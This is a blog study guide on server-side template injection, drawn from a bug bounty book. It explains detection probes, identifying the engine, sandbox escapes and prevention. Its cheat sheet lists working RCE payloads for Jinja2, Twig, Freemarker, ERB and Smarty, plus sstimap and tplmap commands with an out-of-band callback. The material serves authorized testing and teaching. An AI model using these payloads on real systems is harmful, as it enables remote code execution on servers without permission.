---
mermaid: true
title: "Bug Bounty Bootcamp: Part 16 - Template Injection"
date: 2026-12-30 09:00:00 +0200
categories: [Cyber Security, Web Security]
tags: [bug-bounty, bug-bounty-bootcamp, ssti, template-injection, jinja2, rce, web-security, vickie-li]
description: "When input reaches the template engine. A study guide built from Chapter 16 of Vickie Li's Bug Bounty Bootcamp: what server-side template injection (SSTI) is, how it differs from XSS, detecting it with polyglot probes, identifying the engine, escalating from expression evaluation to remote code execution (Jinja2, Twig, Freemarker, Velocity), sandbox escapes, and the fix — don't let user input into templates. Expanded with diagrams and hands-on practice."
image:
  path: /assets/images/posts/bug-bounty-bootcamp/part-16-cover.png
  alt: "Bug Bounty Bootcamp Part 16 - Template Injection"
series: "Bug Bounty Bootcamp"
toc: true
---

Template engines build pages by mixing static markup with dynamic values — `Hello {{ user.name }}`. **Server-Side Template Injection (SSTI)** happens when attacker input is placed into the template *itself* rather than passed in as data, so the engine evaluates it as a template expression. At minimum that leaks server-side data; at worst it's a direct path to **remote code execution**. This part covers how SSTI differs from XSS, how to detect it, identify the engine, escalate to RCE across common engines, and the fix.

---

> **About this series.** I bought my own copy of *Bug Bounty Bootcamp* by Vickie Li (No Starch Press) and wrote these notes in my own words while studying it — a free, independent summary I'm sharing in the hope it helps someone getting into bug bounty. It is **not** a substitute for the book, which goes much deeper: if these notes help you, [buy a copy](https://nostarch.com/bug-bounty-bootcamp) and support the author. Everything here is for education and **authorized** testing only — test only systems you own or have explicit permission to test.
{: .prompt-info }

## Key Takeaways

- **SSTI** occurs when user input is embedded into a server-side template and the engine **evaluates it as template code**, not inert data.
- It's distinct from XSS: XSS runs in the *browser*; SSTI runs in the *template engine on the server* — frequently leading to **RCE**.
- Detect it with **math/polyglot probes** (`{{7*7}}`, `${7*7}`, `#{7*7}`, `<%= 7*7 %>`) and watch for evaluated output (`49`).
- The payload and impact depend on the **engine** — Jinja2, Twig, Freemarker, Velocity, Smarty, ERB, Handlebars — so fingerprint it.
- Escalate by walking the object/class hierarchy the engine exposes to reach OS command execution; some engines run sandboxes you must escape.
- Impact: **server-side data disclosure → RCE**; one of the higher-severity web bugs.
- Fix: **never place user input in templates**; pass it as data to a sandboxed context, use logic-less templates, and patch engines.

---

## What is SSTI, and how is it different from XSS?

Developers sometimes build templates by string-concatenating user input: `render("Hello " + name)` instead of `render("Hello {{ name }}", name=name)`. Now whatever the user types is parsed *as template syntax*. If they type `{{7*7}}` and the page shows `49`, the engine evaluated their input — that's SSTI.

```mermaid
flowchart LR
    SAFE["Safe: input passed as DATA<br/>render(tpl, name=input)"] --> OUT1["Rendered literally"]
    VULN["Vulnerable: input concatenated INTO template<br/>render('Hi ' + input)"] --> EVAL["Engine evaluates input as code"]
    EVAL --> IMPACT["Data leak -> RCE"]
```

| | XSS | SSTI |
| --- | --- | --- |
| Where code runs | Victim's **browser** | **Server** template engine |
| Typical impact | Session theft, act as victim | Data disclosure, often **RCE** |
| Probe | `<script>`/event handlers | `{{7*7}}` and engine variants |
| Fix | Output encoding / CSP | Keep input out of templates |

> **`{{7*7}} = 49` is the tell.** If an arithmetic probe is evaluated and returns the computed result, input is being parsed as a template expression on the server. If it's merely reflected as text or runs in the browser, you're looking at XSS, not SSTI.
{: .prompt-info }

---

## How do you detect SSTI and identify the engine?

Inject a **polyglot** that uses several engines' syntaxes at once and see which evaluates:

```
${7*7}  {{7*7}}  <%= 7*7 %>  #{7*7}  {7*7}  *{7*7}
```

Then fingerprint the engine, because escalation is engine-specific. A common decision probe: does `{{7*'7'}}` yield `7777777` (Jinja2/Twig-style string repetition) or `49` (others)? Error messages, framework headers, and recon (Part 5 tech fingerprinting) also narrow it down.

```mermaid
flowchart TD
    PROBE["Inject polyglot math probe"] --> EVAL{"Evaluated?"}
    EVAL -->|"No"| NOT["Not SSTI (maybe XSS)"]
    EVAL -->|"Yes"| FP["Fingerprint engine"]
    FP --> J["Jinja2 / Python"]
    FP --> T["Twig / PHP"]
    FP --> F["Freemarker / Velocity (Java)"]
    FP --> E["ERB (Ruby), Handlebars (JS), Smarty (PHP)"]
    J --> ESC["Engine-specific escalation"]
    T --> ESC
    F --> ESC
    E --> ESC
```

---

## How do you escalate SSTI to RCE?

The engine exposes objects; the attacker walks from a reachable object to one that can run OS commands. The exact chain is per-engine, but the pattern is the same: **from an accessible object, reach a class/method that executes code**.

| Engine (language) | Escalation idea (concept) |
| --- | --- |
| **Jinja2 (Python)** | Walk `__class__` → `__mro__` → subclasses to reach `os`/`subprocess` and run a command |
| **Twig (PHP)** | Use registered filters/functions (e.g. filter that maps to `system`) |
| **Freemarker (Java)** | `freemarker.template.utility.Execute` to run commands |
| **Velocity (Java)** | Reach `Runtime.exec` via exposed classes |
| **Smarty (PHP)** | `{php}` tags or `system()` via functions (version-dependent) |
| **ERB (Ruby)** | Ruby evaluates directly: backticks/`system` |

Many engines run in a **sandbox** that blocks dangerous access; escalation then becomes a **sandbox escape** — finding an object the sandbox forgot to restrict. Confirm RCE with a benign, observable command (an out-of-band callback) before anything else.

```mermaid
flowchart LR
    SSTI["Confirmed SSTI"] --> ENG["Identify engine"]
    ENG --> OBJ["Enumerate reachable objects/classes"]
    OBJ --> SINK["Reach exec/system sink<br/>(or escape sandbox)"]
    SINK --> RCE["RCE: benign callback first"]
```

> **Prove RCE safely.** As with other RCE classes, demonstrate with a harmless out-of-band callback (DNS/HTTP to your Collaborator) or a trivial, reversible command — never destructive actions. The callback alone establishes critical impact.
{: .prompt-warning }

---

## How is template injection prevented?

```mermaid
flowchart TD
    IN["User input"] --> DATA["Pass as DATA to the template<br/>(never concatenate into it)"]
    DATA --> SANDBOX["Sandboxed / logic-less templates<br/>(no arbitrary object access)"]
    SANDBOX --> PATCH["Patch engine + avoid known escapes"]
    PATCH --> SAFE["Input can't become template code"]
```

- **Never build templates from user input** — always pass user data as *variables* into a fixed template.
- **Use logic-less or sandboxed templates** (e.g. engines/modes that disallow arbitrary object/method access) so even reachable data can't call code.
- **Patch the template engine** and avoid versions with known sandbox escapes.
- **Validate/limit** any feature that legitimately lets users supply templates (e.g. email/notification templating) — isolate it with strict sandboxing and least privilege.

---

## Tools of the Trade

| Tool | Role |
| --- | --- |
| **tplmap** | Detects + exploits SSTI across many engines, auto-escalates to RCE |
| **SSTImap** | Modern maintained fork of tplmap with more engines |
| **Burp Repeater** | Manual polyglot probing + engine fingerprinting |
| **interactsh** | Confirm RCE via a benign OOB callback |
| **PayloadsAllTheThings — SSTI** | Per-engine escalation payload reference |
| **J2EEScan / backslash-powered scanning** | Surfaces server-side injection points |

```mermaid
flowchart LR
    IN["Input reflected server-side"] --> POLY["Burp: inject polyglot {{7*7}} ${7*7} #{7*7}"]
    POLY --> E{"Evaluated (=49)?"}
    E -->|"No"| XSS["Likely XSS, not SSTI"]
    E -->|"Yes"| FP["Fingerprint: {{7*'7'}} -> 7777777 vs 49"]
    FP --> AUTO["tplmap/SSTImap confirm + build RCE"]
    AUTO --> OOB["interactsh callback = RCE proven"]
```

> **tplmap/SSTImap finds the engine and the escape for you.** Point it at the injectable parameter and it fingerprints the engine, confirms evaluation, and attempts the sandbox-escape-to-RCE chain automatically — then reproduce the key payload by hand for the report.
{: .prompt-tip }

---

## Command & Payload Cheat Sheet

Detection polyglot + engine fingerprint:

```
${7*7}${{7*7}}#{7*7}%{7*7}{{7*'7'}}[[${7*7}]]
# {{7*7}}=49 server-side => SSTI.  {{7*'7'}}=7777777 => Jinja2/Twig-style
```

Engine-specific escalation (concept payloads):

```python
# Jinja2 (Python) - walk to os and run a command
{{ ''.__class__.__mro__[1].__subclasses__() }}
{{ cycler.__init__.__globals__.os.popen('id').read() }}
{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}
```

```
# Twig (PHP)
{{ ['id']|filter('system') }}
{{ _self.env.registerUndefinedFilterCallback('system')(['id']) }}
```

```
# Freemarker (Java)
<#assign x="freemarker.template.utility.Execute"?new()>${ x("id") }

# Velocity (Java)
#set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("exec",...)

# ERB (Ruby) - direct
<%= `id` %>   <%= system('id') %>

# Smarty (PHP)
{system('id')}   {php}system('id');{/php}
```

Automated confirmation (lab / in-scope):

```bash
python3 sstimap.py -u 'https://target/page?name=*' --os-cmd 'nslookup x.oast.fun'
tplmap -u 'https://target/page?name=*'
```

Prove RCE with a benign `nslookup`/`curl` to interactsh — a callback is enough; don't run destructive commands.

---

## Good Practice and Common Pitfalls

- **Distinguish SSTI from XSS early** — the `{{7*7}}=49` server-side evaluation is the deciding signal.
- **Fingerprint before escalating** — a Jinja2 payload won't work on Freemarker; wasted payloads look like "not vulnerable."
- **Check user-templating features first** — email templates, custom report builders, and "personalization" fields are classic SSTI homes.
- **Expect sandboxes** — modern engines restrict access; be ready to hunt an escape rather than assume no RCE.
- **Confirm RCE with a callback**, then stop; critical impact is proven without destruction.
- **Report the engine, probe, chain, and proof** so the team can reproduce and fix precisely.

---

## Hands-On Practice

- Complete PortSwigger Academy **SSTI** labs covering detection, engine identification, and RCE.
- Use a polyglot probe to detect evaluation, then fingerprint the engine with `{{7*'7'}}` behavior.
- In a **Jinja2** lab, walk the object hierarchy to reach a command sink and confirm with a benign callback.
- Reproduce an SSTI in a **user-supplied email/notification template** feature.
- Refactor a vulnerable render call to pass input as a variable into a fixed, sandboxed template and verify the probe no longer evaluates.

---

## Frequently Asked Questions

**What's the difference between SSTI and XSS?**  
Both start with user input ending up somewhere it shouldn't, but they execute in different places. XSS runs attacker-controlled JavaScript in the victim's browser; its impact is session theft and acting as the victim. SSTI runs attacker-controlled expressions in the server-side template engine; because that engine can often reach objects that execute code, SSTI frequently escalates to remote code execution. The quick test is whether an arithmetic probe like `{{7*7}}` is evaluated on the server (returns `49`) versus merely reflected as text or executed in the browser.

**How do I detect SSTI without knowing the engine?**  
Inject a polyglot that combines several engines' expression syntaxes — `${7*7}`, `{{7*7}}`, `<%= 7*7 %>`, `#{7*7}` — and watch whether any is evaluated to `49`. Evaluation confirms SSTI. Then fingerprint the specific engine, for example by observing whether `{{7*'7'}}` produces `7777777` (string repetition, Jinja2/Twig-style) or `49`, and by reading error messages and framework signals. Fingerprinting matters because the escalation payload is engine-specific.

**Why does SSTI so often lead to RCE?**  
Template engines expose objects to the template context, and many languages let you navigate from an accessible object to classes and methods that run OS commands — for instance walking Python's class hierarchy in Jinja2 to reach `os`/`subprocess`, or using Freemarker's `Execute` utility in Java. Once input is evaluated as template code, you're effectively scripting inside the server process, so reaching a command-execution sink is often just a matter of finding the right object path.

**What is a template sandbox and how does it affect exploitation?**  
Some engines run templates in a restricted mode that blocks access to dangerous objects and methods, aiming to allow safe user templating. When a sandbox is present, SSTI escalation becomes a sandbox-escape problem: you look for an object or method the sandbox failed to restrict that still leads to code execution. Sandboxes raise the bar and sometimes limit impact to data disclosure, but historically many have had bypasses, so their presence doesn't guarantee safety.

**How is SSTI fixed?**  
The core fix is to never construct templates from user input — pass user-supplied values into a fixed template as data variables, so they're rendered literally and never parsed as template syntax. Use logic-less or sandboxed template modes that forbid arbitrary object and method access, keep the engine patched against known escapes, and for features that legitimately allow user-provided templates, isolate them behind strict sandboxing and least-privilege execution.

---

## Related

- **[Part 15: XML External Entity (XXE)](/posts/bug-bounty-bootcamp-part-15-xml-external-entity-xxe/)** — the previous injection class, into XML parsers.
- **[Part 6: Cross-Site Scripting](/posts/bug-bounty-bootcamp-part-6-cross-site-scripting-xss/)** — the client-side cousin SSTI is often confused with.
- **[Part 18: Remote Code Execution](/posts/bug-bounty-bootcamp-part-18-remote-code-execution/)** — the outcome SSTI frequently drives toward.

---

## References

* [Bug Bounty Bootcamp — Vickie Li (No Starch Press)](https://nostarch.com/bug-bounty-bootcamp) — the book this series is built from.
* [HackTricks — SSTI](https://book.hacktricks.xyz/pentesting-web/ssti-server-side-template-injection) — per-engine escalation payloads.
* [PayloadsAllTheThings — Server Side Template Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
* [tplmap](https://github.com/epinna/tplmap) · [SSTImap](https://github.com/vladko312/SSTImap) — automated detection/exploitation.
* [HackerOne Hacktivity](https://hackerone.com/hacktivity) — disclosed SSTI-to-RCE reports.
* [PortSwigger — Server-side template injection](https://portswigger.net/web-security/server-side-template-injection) · [Exploiting SSTI](https://portswigger.net/research/server-side-template-injection)
* [OWASP — Testing for Server-Side Template Injection](https://owasp.org/www-project-web-security-testing-guide/)
* [PayloadsAllTheThings — SSTI](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Server%20Side%20Template%20Injection)
* [CWE-1336: Improper Neutralization of Special Elements Used in a Template Engine](https://cwe.mitre.org/data/definitions/1336.html)

---

The injection classes so far exploit specific parsers and engines. The next part steps back to the bugs that don't fit a signature at all: **Application Logic Errors and Broken Access Control**, where the flaw is in what the application *decides to allow*.
